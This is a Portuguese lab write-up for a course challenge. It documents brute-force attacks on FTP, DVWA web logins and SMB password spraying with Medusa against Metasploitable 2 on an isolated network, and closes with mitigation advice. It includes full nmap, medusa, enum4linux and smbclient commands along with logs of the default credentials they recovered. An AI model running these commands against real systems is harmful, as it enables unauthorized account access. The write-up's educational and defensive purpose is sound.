# [DIO] Desafio: Simulação de Ataque Brute Force de Senhas com Medusa e Kali Linux

Este projeto documenta a execução e análise de vulnerabilidades de autenticação em um ambiente controlado, simulando ataques de força bruta em diferentes serviços (FTP, Web e SMB). O objetivo é demonstrar o processo de ataque e as medidas de mitigação necessárias.

##   Tecnologias e Configuração do Ambiente

| Recurso | Descrição |
| :--- | :--- |
| **Máquina Atacante** | Kali Linux (VM) |
| **Máquina Alvo** | Metasploitable 2 e DVWA (Damn Vulnerable Web Application) |
| **Ferramenta Principal** | Medusa |
| **Endereço IP do Alvo** | 192.168.56.101 |
| **Configuração de Rede** | Host-Only / Rede Interna |

---

## 1. Wordlists Utilizadas

As seguintes listas de usuários e senhas foram criadas via linha de comando para simular as tentativas de autenticação e estão anexadas ao repositório:

* **`users.txt`**: Wordlist de usuários usada em cenários FTP/DVWA.
* **`pass.txt`**: Wordlist de senhas usada em cenários FTP/DVWA.
* **`smb_users.txt`**: Lista de usuários para o ataque Password Spraying.
* **`senhas_spray.txt`**: Lista de senhas para o ataque Password Spraying.

---

## 2. Simulações de Ataque de Força Bruta

### 2.1. Cenário 1: Força Bruta em Serviço FTP (vsFTPd 2.3.4)

O primeiro passo foi identificar o serviço e sua versão. Em seguida, o Medusa foi utilizado para testar todas as combinações das wordlists.

#### A. Reconhecimento (Nmap)
O Nmap confirmou o serviço e a versão vulnerável do FTP:

```bash
nmap -sV -p 21 192.168.56.101
# ...
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
# ...
B. Execução do Ataque (Medusa)
O ataque de força bruta identificou as credenciais válidas:

Comando:

Bash

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
Evidência de Sucesso:

2025-10-07 14:17:55 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
C. Validação de Acesso
A credencial msfadmin:msfadmin foi validada com sucesso via cliente FTP:

Bash

┌──(kali㉿kali)-[~]
└─$ ftp 192.168.56.101
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): msfadmin
331 Please specify the password.
Password: 
230 Login successful.
# ...
2.2. Cenário 2: Força Bruta em Formulário Web (DVWA)
Este ataque utilizou o módulo http do Medusa para mapear os campos de login e a mensagem de falha do DVWA, explorando a ausência de rate limiting.

Comando Medusa:

Bash

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
Evidência de Sucesso (Credenciais Encontradas):

2025-10-07 14:21:46 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (1 of 4, 10 complete) Password: password (3 of 4 complete)
2025-10-07 14:21:46 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
2.3. Cenário 3: Password Spraying em Serviço SMB
O ataque foi focado no protocolo SMB e utilizou a técnica de Password Spraying após a enumeração de usuários.

A. Enumeração de Usuários
O enum4linux foi utilizado para coletar uma lista inicial de usuários válidos (saída completa no enum4_output.txt).

Comando Enumeração:

Bash

enum4linux -a 192.168.56.101 | tee enum4_output.txt
B. Execução do Ataque (Medusa - Password Spraying)
O Medusa usou o módulo smbnt com wordlists específicas para testar poucas senhas contra múltiplos usuários:

Comando Medusa:

Bash

medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
(Inserir o log de sucesso do ataque Medusa SMB, mostrando a credencial encontrada)

C. Validação de Acesso
A credencial msfadmin (usuário) foi validada com sucesso usando o cliente SMB, que listou os compartilhamentos da máquina:

Comando Validação:

Bash

smbclient -L //192.168.56.101 -U msfadmin
Evidência de Sucesso:

Bash

└─$ smbclient -L //192.168.56.101 -U msfadmin
Password for [WORKGROUP\msfadmin]:
# ...
        Sharename       Type      Comment
        ---------       ----      -------
# ...
        msfadmin        Disk      Home Directories
# ...
3. Recomendações de Mitigação e Segurança
Para proteger um sistema contra os ataques demonstrados, as seguintes medidas são recomendadas:

Bloqueio de Contas (Rate Limiting): Aplicar limites de tentativas de login falhas (ex: 3 a 5) antes de bloquear a conta por um período.

Autenticação Multifator (MFA/2FA): Implementar MFA em todos os serviços críticos.

Políticas de Senha Forte: Forçar o uso de senhas complexas e longas (mínimo de 12 caracteres) e usar hash de senha forte.

Desativar Serviços Desnecessários: Desligar serviços de rede (como o FTP, se não for essencial) ou garantir que eles só sejam acessíveis através de VPNs ou firewalls com regras restritas.

Monitoramento: Monitorar ativamente logs de autenticação para detectar e alertar sobre atividades de força bruta ou spraying.

  Anexos do Repositório (Evidências e Wordlists)
Os seguintes arquivos de evidência e wordlists foram anexados ao repositório:

users.txt (Lista de usuários utilizada nos testes de brute force)

pass.txt (Lista de senhas utilizadas nos ataques)

smb_users.txt (Lista de usuários SMB enumerados)

senhas_spray.txt (Tentativas de password spraying realizadas)

enum4_output.txt (Log completo da enumeração SMB)

dvwa-log-sucesso.txt (Log do sucesso no DVWA)

ftp-validacao-login.txt (Log da validação do FTP)

smb-validacao-login.txt (Log da validação do SMB)







